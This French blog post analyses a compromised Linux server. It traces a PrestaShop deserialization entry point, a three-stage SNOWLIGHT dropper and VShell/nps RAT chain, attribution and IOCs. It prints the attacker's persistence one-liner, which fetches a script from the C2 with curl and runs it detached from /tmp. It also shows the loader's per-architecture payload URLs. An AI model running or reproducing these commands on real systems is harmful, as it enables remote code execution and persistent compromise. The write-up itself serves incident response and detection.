---
title: "SNOWLIGHT & VShell : une chaîne de livraison C2 en trois stages"
date: 2026-07-10 12:00:00 +0200
description: "Un serveur Linux se fait trouer via un 0-day dans le module PrestaShop ps_facetedsearch (CVE-2026-54159), et récupère un implant en trois stages : un loader shell qui fingerprint l'hôte, un minuscule dropper multi-architecture qui s'enregistre auprès du C2 sur une trame de 40 octets et exécute son payload en mémoire, fileless, et un RAT Go obfusqué avec garble construit sur le framework de proxy nps. La livraison correspond à la chaîne SNOWLIGHT vers VShell."
tags: [malware, reverse, linux, c2, forensics]
lang: fr
ref: fileless-loader-nps-rat
permalink: /fr/articles/fileless-loader-nps-rat/
draft: true
---

# Introduction

Celui-là a commencé comme un incident et s'est transformé en rabbit hole le temps d'un week-end. Un serveur Linux s'est fait compromettre, l'équipe de réponse a fait son boulot, et je suis reparti avec une poignée de binaires attaquants et une question que je n'arrivais pas à lâcher : c'est quoi ce truc, comment il se met en place, et à qui il appartient.

Tout ce qui suit est de l'**analyse statique uniquement**, faite dans un conteneur Exegol isolé. Rien n'a été détoné contre un C2 live.

# Sommaire

- [Contexte](#contexte)
- [La commande de persistance](#la-commande-de-persistance)
- [Cartographier le C2](#cartographier-le-c2)
- [Stage 1 - le loader](#stage-1---le-loader)
- [Stage 2 - le dropper (SNOWLIGHT)](#stage-2---le-dropper-snowlight)
- [Stage 3 - le payload (VShell)](#stage-3---le-payload-vshell)
- [La chaîne, de bout en bout](#la-chaîne-de-bout-en-bout)
- [Attribution](#attribution)
- [Ce que je n'ai pas réussi à obtenir](#ce-que-je-nai-pas-réussi-à-obtenir)
- [Indicateurs de compromission](#indicateurs-de-compromission)

# Contexte

Un serveur Linux a été compromis sur environ trois jours fin mai 2026, dans un périmètre d'une centaine de machines. La box appartenait à une boîte d'hébergement et de développement web - techniquement affûtée côté IT, légère côté sécurité.

L'accès initial était la partie intéressante : un **0-day dans `ps_facetedsearch`**, le module de recherche à facettes de PrestaShop, donnant l'exécution de commandes à distance sur le serveur. Il a depuis été publié sous le nom [CVE-2026-54159](https://github.com/advisories/GHSA-m5f5-28qr-9g9r) (CVSS 10.0, corrigé en 4.0.4) : les valeurs des sliders de prix et de poids lues dans l'URL finissent sérialisées dans le cache de filtres du module, et `getFromCache()` les relit avec un `unserialize()` brut. Une seule requête front-office non authentifiée suffit à injecter un objet PHP dont la gadget chain écrit un webshell dans le répertoire du module. À partir de là l'attaquant a tiré des secrets applicatifs (clés d'API, identifiants de base de données), lu des données sensibles dans les bases, et installé de la persistance. La machine était trop compromise pour qu'on puisse encore lui faire confiance, donc elle a été reconstruite de zéro et la stack durcie. Mon boulot ici reprend après ça, avec le mécanisme de persistance qu'ils ont laissé derrière eux.

# La commande de persistance

La persistance tenait sur une ligne :

```bash
(curl -fsSL -m60 http://193[.]239[.]XXX[.]XXX:443/slt -o /tmp/.slt 2>/dev/null; \
 setsid sh /tmp/.slt </dev/null >/dev/null 2>/dev/null)
```

Trois gestes : récupérer un script depuis un serveur distant, le déposer dans un fichier temporaire caché, l'exécuter détaché et silencieux en arrière-plan. C'est cet endpoint `/slt` que j'ai tiré comme un fil.

![Est-ce que je devrais explorer le C2 ? Fais-le.](/assets/img/fileless-loader-nps-rat/meme-explore-c2.png)

# Cartographier le C2

Avant de toucher au script, j'ai regardé où il pointait. Un petit passage Shodan sur l'adresse du C2 :

![Scan Shodan du serveur C2](/assets/img/fileless-loader-nps-rat/01-shodan-c2.png)

Hong Kong, hébergé chez M247 (AS9009), deux ports ouverts : `443` et `9191`. Le port `9191` répond `401 Unauthorized` avec une auth HTTP Basic - c'est la console web de nps, ce qui compte pour plus tard. Les deux ports sont derrière un NGINX. Donc le « C2 » est un serveur nps avec un front web, ce qui est déjà un indice fort sur ce que va être le payload.

# Stage 1 - le loader

`/slt` est un script shell. Le voici :

![Le script shell du loader](/assets/img/fileless-loader-nps-rat/03-loader-sh.png)

C'est un loader compact et bien foutu. En le déroulant :

- Il trouve un répertoire inscriptible en testant au `touch` `/usr/local/bin`, `/usr/libexec` et `/usr/bin`, puis `cd` dans le premier qui passe, et l'ajoute au `PATH`.
- Il construit quatre URL de téléchargement, une par cible Linux - `l64`, `l32`, `a64`, `a32` - toutes pointant sur le C2 avec une query paramétrée :

```
http://193[.]239[.]XXX[.]XXX:443/?h=<ip-c2>&p=443&t=tcp&a=l64&stage=true
```

- `h=` est l'IP du C2, `p=` le port, `t=` le transport, `a=` l'architecture.
- Il lit `uname -m` et mappe l'hôte vers la bonne URL : `x86_64` → `l64`, `i386`/`i686` → `l32`, `aarch64` → `a64`, `armv7l` → `a32`. Puis il récupère le stage suivant avec ce qui traîne sur la box - `curl`, avec un repli sur `wget`, puis sur un one-liner `python` `urllib`.
- Il fait un `chmod +x` sur le téléchargement et le lance en `nohup` et en arrière-plan depuis le répertoire où il a atterri.

Le loader ne référence que quatre architectures Linux, mais comme le C2 sert ce que vous demandez dans `a=`, vous pouvez aussi tirer les builds **Windows** à la main avec `a=w32` et `a=w64`. Donc je l'ai fait - les six.

![ls et file sur les six droppers](/assets/img/fileless-loader-nps-rat/02-droppers-file.png)

Six petits binaires, 3 à 11 Ko, non strippés : ELF pour ARM, aarch64, x86 et x86-64, plus deux builds PE Windows. Ce sont les **droppers**, pas le payload - le boulot du loader se résume à choisir le bon et à le lancer.

# Stage 2 - le dropper (SNOWLIGHT)

Le dropper, c'est là que le tradecraft apparaît. Reconstruit, il fait ceci :

```
Dropper SNOWLIGHT (ELF)
 1. fingerprint      archi CPU, infos réseau
 2. enregistrement   trame de 40 octets -> C2:443
      offset  taille  champ                                send()
      0..5    6       tag d'archi, espaces ("l64   ")      #1
      6..7    2       port, big-endian (443 = 0x01BB)      #2
      8..39   32      IP du C2, ASCII, complétée par NUL   #3
 3. réception        payload VShell, HTTP en clair sur 443
 4. mmap RWX         exécution en mémoire, rien sur disque
 5. prctl(PR_SET_NAME) -> "[kworker/2]"
```

1. **Fingerprint l'hôte plus en profondeur** - architecture CPU et détails réseau.
2. **S'enregistre auprès du C2 via une trame de 40 octets** sur le port 443, envoyée en trois `send()` distincts : un tag d'architecture de 6 octets complété par des espaces (`"l64   "`), un port de 2 octets en big-endian (`443` = `0x01BB`), et l'IP du C2 sur 32 octets en ASCII complété par des NUL.
3. **Reçoit le vrai payload** depuis le C2 par HTTP en clair.
4. **Alloue de la mémoire anonyme RWX** (`mmap`) et exécute le payload **fileless** - rien n'est écrit sur le disque.
5. **Masque le processus** avec `prctl(PR_SET_NAME)`, se renommant `[kworker/2]` pour passer pour un thread noyau légitime dans une liste de processus.

Pour tirer les payloads sans exécuter de code attaquant, j'ai écrit un petit émulateur de ce handshake et demandé au C2 chaque architecture :

![L'émulateur de handshake récupérant les payloads du stage 2](/assets/img/fileless-loader-nps-rat/05-handshake-stage2.png)

L'enregistrement de 40 octets se décode exactement comme prévu (`6c 36 34 20 20 20` = `"l64   "`, `01 bb` = 443, puis l'IP), et le C2 m'a renvoyé sans broncher un payload d'environ 7,9 Mo par architecture. Ce sont les binaires de second stage, et leurs hashes sont dans les IOC plus bas.

# Stage 3 - le payload (VShell)

Le payload est un gros binaire Go, lié statiquement et strippé, obfusqué avec **garble**. Les noms de symboles sont manglés et les infos de build effacées, mais garble laisse les littéraux de chaînes intacts par défaut, et ce sont les chaînes qui trahissent : le vocabulaire de multiplexage et de bridge (`the web_user may have been occupied!`, le handshake bridge/`vKey`, les chaînes de ping/health-check `nps-mux`) c'est du **nps** - le framework chinois de proxy intranet `ehang-io/nps` - transformé en RAT.

```
Beacon VShell (RAT basé sur nps), processus "[kworker/2]", mémoire uniquement

  [kworker/2]  <==== chiffré ====>  193[.]239[.]XXX[.]XXX:443

  fonctionnalités nps :
  ├─ tunnel TCP/UDP (proxy SOCKS5)
  ├─ shell distant
  ├─ upload / download de fichiers
  └─ pivot réseau interne
```

- Processus apparent : `[kworker/2]`, le même masque que le dropper.
- Résident en mémoire uniquement - fileless.
- Un beacon **chiffré** vers le C2 sur le 443, keyé par du matériel échangé à la connexion initiale (donc la crypto en live n'est pas récupérable statiquement).
- Le jeu de fonctionnalités de nps, weaponisé : un **proxy SOCKS5** TCP/UDP pour pivoter dans le réseau interne, l'exécution de **shell** à distance, l'**upload/download de fichiers**, et le **pivot réseau** interne.

# La chaîne, de bout en bout

```mermaid
sequenceDiagram
    autonumber
    participant V as Victime (Linux)
    participant C as C2 · HK / M247 / nps
    rect rgba(80, 250, 123, 0.08)
        Note over V,C: Stage 1 · loader
        V->>C: GET /slt
        C-->>V: loader.sh (en clair)
        Note over V: uname -m → choisit l64 / l32 / a64 / a32
    end
    rect rgba(255, 184, 108, 0.08)
        Note over V,C: Stage 2 · dropper SNOWLIGHT
        V->>C: GET /?a=#lt;arch#gt;&stage=true
        C-->>V: dropper SNOWLIGHT (en clair)
        V->>C: enregistrement 40 octets sur :443 (3 × send)
        C-->>V: payload VShell, ~7,9 Mo par archi
        Note over V: mmap RWX, exécution fileless<br/>prctl → [kworker/2]
    end
    rect rgba(255, 85, 85, 0.08)
        Note over V,C: Stage 3 · VShell (nps)
        V-)C: beacon chiffré sur :443
        C-)V: shell distant · pivot SOCKS5 · fichiers
    end
```

Trois stages, chacun avec un seul boulot : le loader fingerprint et sélectionne, le dropper s'enregistre et exécute le payload depuis la mémoire, le payload maintient le tunnel chiffré et transforme l'hôte en foothold.

# Attribution

La chaîne **SNOWLIGHT → VShell** est bien documentée, et c'est une combinaison utilisée par plusieurs clusters APT liés à la Chine ; les premières traces de ce genre de chaîne remontent à 2024. Les TTP de livraison ici - le loader `/slt` en clair, la récupération du dropper paramétrée par architecture, l'enregistrement de 40 octets, la masquerade fileless `mmap`+`prctl` - collent avec ces rapports.

Deux notes d'honnêteté, parce que l'attribution c'est là qu'il est le plus facile d'en faire trop :

- Ce que les binaires **prouvent**, c'est nps : les chaînes `nps-mux` et nps `bridge`/`web_user` sont mot pour mot. Ça, c'est de la preuve dure.
- Le rattachement à la famille **VShell** repose sur un comportement de campagne correspondant aux rapports publics SNOWLIGHT/VShell, pas sur un diff au niveau du code contre un échantillon VShell publié. Je suis confiant sur la chaîne ; traitez l'étiquette de famille exacte comme hautement probable plutôt que prouvée.

Les détails d'attribution ont été transmis aux gens dont c'est le métier. C'est aussi loin que je l'emmènerai ici.

# Ce que je n'ai pas réussi à obtenir

L'analyse statique a un plafond, et je préfère le nommer que le maquiller. La **configuration du C2 en live** - la clé du beacon, les canaux secondaires éventuels, les paramètres opérateur - est négociée et déchiffrée à l'exécution, donc elle n'est pas récupérable depuis les binaires. La tirer demanderait une détonation contrôlée dans un labo isolé, idéalement contre mon propre serveur nps. C'est l'étape logique suivante et c'est hors scope pour une passe purement statique.

# Indicateurs de compromission

**Accès initial**

- CVE-2026-54159 — injection d'objet PHP dans `ps_facetedsearch` de PrestaShop (>= 3.0.0, < 4.0.4), RCE non authentifiée, exploitée en 0-day. Corrigée en 4.0.4. ([GHSA-m5f5-28qr-9g9r](https://github.com/advisories/GHSA-m5f5-28qr-9g9r))
- Source de l'exploitation : `13.250.207.208` (a envoyé la requête de désérialisation `ps_facetedsearch`)
- IP de test de connectivité vues dans les commandes attaquant : `23.151.104.249`, `44.222.248.204`

**Réseau**

- C2 : `193.239.86.140:443` (aussi `:9191`, console web nps derrière HTTP Basic / NGINX)
- Hébergement : M247 (AS9009), Hong Kong
- Endpoint du loader : `GET /slt`
- Récupération du dropper : `GET /?h=193.239.86.140&p=443&t=tcp&a=<arch>&stage=true` — `<arch>` parmi `l64` (linux_amd64), `l32` (linux_i386), `a64` (linux_arm64), `a32` (linux_arm), `w64` (windows_amd64), `w32` (windows_i386)

**Artefacts hôte**

- Persistance : `curl … /slt -o /tmp/.slt; setsid sh /tmp/.slt`
- Loader sur disque : `/tmp/.slt`
- Nom de fichier du dropper sur disque : `8a1736b5tcp` (depuis le loader)
- Webshell déposé par la chaîne CVE-2026-54159 : `z.php` dans `modules/ps_facetedsearch/`
- Masque de processus : `[kworker/2]` via `prctl(PR_SET_NAME)` (un vrai kworker a un `/proc/<pid>/exe` vide)
- Exécution fileless : `mmap` anonyme RWX, aucun payload sur le disque
- Enregistrement C2 : trame de 40 octets, 3× `send()` (tag d'arch / port big-endian / IP complétée par des NUL)

**Hashes de fichiers (SHA-256)**

- Script loader du stage 1 (`/slt`) : `177f2d79e33408fe4a04f4f9e76382168d2c3454c56b46b29c8bc1b6e647ab49`
- Webshell `z.php` : `00ebe819ab51bf33cf2f5bc9b5fac4084f9e18f8a568fbc0d34f078a949e526b`

Dropper SNOWLIGHT :

- linux_amd64 : `f1fb5ec1fbbec957c09e6129650a12564b0b8a42369244e01e335d3d73f8d8d0`
- linux_i386 : `79dd6c9aff75a3c13fec5b75b513f12f86b1b2bbd281eda04832075fa16ebcf0`
- linux_arm64 : `42a3cc125ca4abe72851e87929a2258c52335fb122f4b4257577219bbd0324f3`
- linux_arm : `5ed54f839da921f93a0187399de4339bb38a7c827c8593c2115a0bb4912ee9dc`
- windows_amd64 : `8e288fb76e1552b2c695e2e77ba1eee4fd55056c292cf2e5138e773bacbb09a5`
- windows_i386 : `1c5274e8464c3f70075d52d6d4d72c6f6aa8c1a8c917f3a690e95fc37633b910`

Payload VShell, tel que streamé par le C2 (brut) :

- `l64` : `a4be8f430cae6901068262ec78788a1fa0ae227397efcb02a4465eedae541795`
- `l32` : `83f5a5efa76137601674025d65a6846cc5cb55722fc663795d6702aecdcf16ea`

Payload VShell, après décodage (se déclare v3.0.2) :

- `l64` : `e3247e92233fb8487d5d440cdf25d602caf9d6add7a7807ef1f51761432e5393`
- `l32` : `bc35bcfcc631ce2384b47d5ea1998397ed2165d827c22a949ef95c555eaca465`
- `a64` : `f941409e92646e2c28fb15be72d544a8e28868c754d478e2cdf5f890c1390dbf`
- `a32` : `8293c23545ebe28fed3401e69747d87fabe54fbe76125bf7f52fdc05beb4512d`
- `w64` : `387276e3786780ad695e8b6759166071a809843578dc5e9d6e584431bb8185da`
- `w32` : `c334006c4c4c05bb2eebdee1810fdd9d68e20d400387aa5b37d7ca26945a9c4d`

**Fingerprints du payload**

- Go obfusqué avec garble ; chaînes nps / nps-mux (`the web_user may have been occupied!`, `mux: ping time out`)

---

La liste complète des IOC est disponible au format STIX 2.1 : [`ioc/fileless-loader-nps-rat.stix.json`](/files/ioc/fileless-loader-nps-rat.stix.json.html) ([raw](/raw/ioc/fileless-loader-nps-rat.stix.json)).
